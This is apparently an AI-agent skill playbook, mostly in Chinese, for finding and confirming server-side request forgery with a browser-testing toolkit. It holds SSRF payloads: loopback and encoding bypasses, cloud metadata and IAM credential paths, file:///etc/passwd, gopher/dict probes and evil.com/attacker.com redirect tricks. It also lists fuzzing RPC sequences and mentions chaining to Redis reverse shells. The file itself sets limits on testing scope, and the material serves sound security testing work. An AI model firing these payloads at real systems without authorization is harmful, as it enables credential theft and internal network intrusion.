---
name: ssrf-server-side-request-forgery
description: >-
  SSRF playbook. Use when the server fetches URLs, resolves hostnames, imports remote content, or can be driven toward internal networks, cloud metadata, or secondary protocols.
---
> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。完整云元数据端点、内网服务利用、Gopher/Redis 链、编码绕过与 CVE 利用见 `references/ssrf_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 路由 · 指纹识别 · 盲打检测 · 决策树）。具体载荷/命令/利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：按下述 ①–⑦ 步执行（secbrowser 唯一执行底座）。
> ① **怎么想（思路来源）**：别只找名叫 `url` 的参数。2026 年的共识是「**每一个能触发服务端出站请求的输入都算 SSRF 入口**」——图片加载器、PDF/报表生成、Webhook 回调、预览/转码服务、文件上传解析（SVG/Office 文档）、URL 抓取、开放重定向的落地页、导入功能（导入 URL/导入 CSV 里的地址）、甚至"填了公司地址就自动抓取物流"的富文本字段。另一条常被忽略的通道是**目标自己就是"出站方"**：SSRF 现在更多被当作横向移动的跳板（打进内网 admin、取云 metadata 拿凭据），而不只是"读个内网端口"。
>
> ② **怎么构造（变形清单，按无害优先）**：
> - 回显型（最快）：`http://127.0.0.1/` · `http://localhost/` · `http://[::1]/` · `http://0177.0.0.1/`（八进制）· `http://2130706433/`（十进制整型）· `http://127.1/`（短格式）—— 这几组绕过的是"字符串黑名单"，**都是无外连的本地地址，零外部影响**
> - 云 metadata：`http://169.254.169.254/latest/meta-data/`（AWS）· `http://metadata.google.internal/computeMetadata/v1/`（GCP，需 `Metadata-Flavor: Google` 头）· `http://100.100.100.200/latest/meta-data/`（阿里云）
> - 协议变形：`file:///etc/passwd`（判读本地文件）· `gopher://`（仅判协议是否被禁，不发真实 payload）· `dict://` · `ftp://`
> - 绕过 URL 校验：URL 编码（`http://127.0.0.1%2f`）· 大小写混写 · `http://evil.com@127.0.0.1/`（userinfo 混淆）· `http://127.0.0.1.evil.com/`（子域/后缀混淆）· `http://xn--127-0-0-91f.xn--fiqs8s/`（IDN 编码）· 换行注入 `%0d%0a` · 双协议 `http://127.0.0.1 http://x`
> - 盲打（无回显）：换成自建 OOB 地址，见 ③
> - **变形批量跑**：把上面清单做字典，`intruder.run` 带 `match` 过滤，一次筛出哪些变形真的出网
>
> ③ **怎么判成功/失败信号**：
> - 回显型：响应长度/内容与基线不同（`diff.autoBaseline` 抑制随机数与时间噪声）；出现内网服务特征串、WebLogic/Confluence 标题、内网框架报错页
> - 端口探测型：状态码/耗时差异；**注意用 `ratelimit.probe` 先摸清自身限流阈值**，否则连发会被当攻击封禁
> - 盲打型：`webhook.start` 起本地回调服务 → 让目标请求 `http://$OOB_HOST:PORT/ssrf-<探针名>` → `webhook.list` 看是否回连。回连 = 确认出网能力 + 拿到"目标用什么 UA/什么协议出网"；**不请求内网真实敏感路径，只打自己的 OOB 域名**
> - 失败信号：全部被同一层 WAF 拦截（响应头/体完全一致）→ 先 `match` 定位拦截特征，换变形而不是硬刚
>
> ④ **失败换哪个维度**：① 入口维度（换入口：URL 参数→图片字段→Webhook 地址→文件里的 URL→XML/SVG 内容）② 协议维度（换 gopher/file/dict 判协议白名单）③ 编码维度（换 URL/双编码/IDN）④ 时序维度（回显型探测没差异时转盲打，用 OOB 判定）⑤ **业务维度**（问自己：这个系统为什么需要出站请求？物流/发票/预览/同步——每种业务都有对应的可信目标列表，比盲扫内网有效得多）
>
> ⑤ **具体 RPC 序列**：
> ```
> # 1) 摸入口：抓业务流，定位所有"填 URL 就出站"的输入点
> browser.navigateAndCapture {"url":"<业务页>","waitMs":2000}
> packet.search {"query":"url="}                      # 或 keyword/regex 找可疑参数
> # 2) 回显型基线比对
> repeater.send {"request":{"method":"POST","url":"<目标接口>","body":{...}},"useBrowserSession":true}
> repeater.send {"request":{...,"body":{"param":"http://127.0.0.1/"}},"match":"127.0.0.1|localhost|169.254"}
> # 3) 变形批量（本地地址族 + 编码绕过族一起跑）
> intruder.run {"target":{"url":"<目标接口>","method":"POST"},"positions":{"param":"§"},"payloads":[...],"mode":"sniper","onlyAnomalies":true,"autoThrottle":true}
> # 4) 盲打：起 OOB，回连确认
> webhook.start {"port":0}                          # 返回端口与 token
> repeater.send {"request":{...,"body":{"param":"http://$OOB_HOST:<port>/ssrf-probe"}}}
> webhook.list {}
> # 5) 元数据（只取 role/identity 这类身份类证据，不取临时密钥全文）
> repeater.send {"request":{...,"body":{"param":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}}}
> # 6) 需要时（仅当目标有源码）定位出站调用点
> whitebox.map {"repoPath":"<repo>","request":{"method":"POST","url":"<接口路径>"}}
> ```
>
> ⑥ **判定的硬门槛**：报告 SSRF 前必须拿到**服务端确实发起了该请求**的证据（回显差异 / OOB 回连 / 云 metadata 响应三者之一）。只有"参数可控"不算漏洞。
>
> ⑦ **红线**：只打自己 OBOX 域名与**无外连的本地回环地址**；**禁止**拿 SSRF 去打内网真实业务/扫内网端口段/读云凭据全文（只需证明"能取到"并给脱敏样例）；不做 DoS（不用大文件/慢协议打超时）。`gopher` 仅判协议白名单，不构造二阶利用链。


**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查（基于原文）
- **触发关键词**：服务端取 URL、内网/云元数据、协议利用、盲 SSRF
- **核心检测**：
```text
http://127.0.0.1/
http://169.254.169.254/latest/meta-data/
```
- **验证要点**：
  - 用 Collaborator/interact.sh 检测服务器外连确认 SSRF
  - 无回连时用时序分析（开放端口快、关闭端口慢）
  - 尝试访问云元数据端点 169.254.169.254
  - 测试 localhost/内网 IP 变体绕过过滤
  - 盲 SSRF 用 DNS/HTTP 回调与错误差异判断

# SKILL: Server-Side Request Forgery (SSRF) — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Expert SSRF techniques. Covers URL filter bypass, cloud metadata endpoints, protocol exploitation, blind SSRF detection, and chaining to RCE. Base models know basic 169.254.169.254 — this file covers what they miss. For real-world CVE chains, DNS Rebinding deep dives, K8s SSRF, and SSRF → Redis → RCE full exploitation, load the companion [SCENARIOS.md](./SCENARIOS.md).

## 0. QUICK START

### Extended Scenarios

Also load [SCENARIOS.md](./SCENARIOS.md) when you need:
- WebLogic SSRF (CVE-2014-4210) — `uddiexplorer/SearchPublicRegistries.jsp` + `operator` parameter + `%0D%0A` CRLF to inject Redis commands
- SSRF → internal Redis → write crontab reverse shell complete payload chain
- DNS Rebinding deep dive — TTL=0 trick, initial-legit→second-internal resolution, `rbndr.us` service
- Kubernetes SSRF (CVE-2020-8555) and bypass (CVE-2020-8562) via DNS rebinding
- SSRF through PDF/screenshot generators — `<iframe>` and `<img>` in HTML-to-PDF
- Gopher protocol full TCP injection — Redis, MySQL, FastCGI payloads via Gopherus
- URL parser confusion for filter bypass — `#@`, `\@`, `%00@`, IPv6-mapped IPv4

如果只是刚发现一个会取 URL 的参数，直接在这里做第一轮确认即可。

### First-pass payloads

```text
http://127.0.0.1/
http://localhost/
http://169.254.169.254/latest/meta-data/
http://[::1]/
http://127.1/
```

### Host validation bypass families

| Validation Type | Try |
|---|---|
| blocks `localhost` string | `127.0.0.1`, `127.1`, `[::1]` |
| blocks direct IP only | internal DNS name, decimal/octal/hex IP forms |
| allowlist by prefix | username part, subdomain confusion, redirect chain |
| follows redirects | benign external URL redirecting to internal target |
| parses once, fetches twice | mixed encoding or DNS rebinding style targets |

### Protocol routing

| Goal | Protocol / Target |
|---|---|
| cloud credentials | metadata HTTP endpoints |
| internal HTTP admin | `http://127.0.0.1:port/` |
| Redis / raw TCP style abuse | `gopher://` |
| local file read candidate | `file://` |
| dictionary / banner tests | `dict://` |

---

## 1. FINDING SSRF SURFACE

Look for **any parameter containing DNS names, IP addresses, or URLs**:

```
loc=           url=        path=         endpoint=
imageUrl=      dest=       redirect=     uri=
callback=      load=       file=         resource=
link=          src=        data=         ref=
```

**Less obvious SSRF vectors**:
- PDF/screenshot generation (URL to capture)
- Webhook configuration fields
- Import/export via URL (CSV import, RSS/Atom feeds)
- OAuth redirect URI (sometimes triggers server-side fetch)
- `X-Forwarded-Host` / `X-Real-IP` headers in proxy chains
- XML `DOCTYPE` with external entity (`file://`, `http://`)
- GraphQL `@link` directive (federation)
- Content-Type: `text/html` pages parsed for `<link>` preload headers
## 6. BLIND SSRF DETECTION

When response doesn't reflect fetched content:

1. **secbrowser webhook（OOB 外带，原 Burp Collaborator） / interact.sh**: check for DNS + HTTP request from server
2. **Pingback/webhook abuse**: configure application's own webhook to your URL
3. **Timing analysis**: Internal open port vs closed port response time difference
4. **Error analysis**: Different error messages for "host not found" vs "connection refused" vs "timeout" reveal internal network topology
## 8. SSRF + FILTER BYPASS DECISION TREE

```
SSRF parameter found?
├── Try http://169.254.169.254/ directly → blocked?
│   ├── Try decimal/hex/octal variants
│   ├── Try IPv6 variants [::ffff:169.254.169.254]
│   ├── Try DNS rebinding (nip.io, custom NS)
│   └── Try redirect: attacker.com → 169.254.169.254 (302)
│
├── Try http://127.0.0.1/ → blocked?
│   ├── Try 127.1 / 127.0.1 / 0x7f000001 / 2130706433
│   ├── Try localhost → might not be blocked
│   └── Try IPv6 [::1]
│
├── What protocols are allowed?
│   ├── dict:// → test Redis, Memcached
│   ├── gopher:// → full TCP data injection (target Redis/SMTP)
│   ├── file:// → local file read
│   └── sftp:// ldap:// ftp:// → network interactions
│
└── Blind SSRF → use secbrowser webhook（OOB 外带，原 Burp Collaborator）
    └── DNS-only → use DNS rebinding or SSRF with OOB DNS
```
> 具体 SSRF 载荷 / 命令 / 利用步骤见 `references/ssrf_details.md`（需要时显式 Read）。
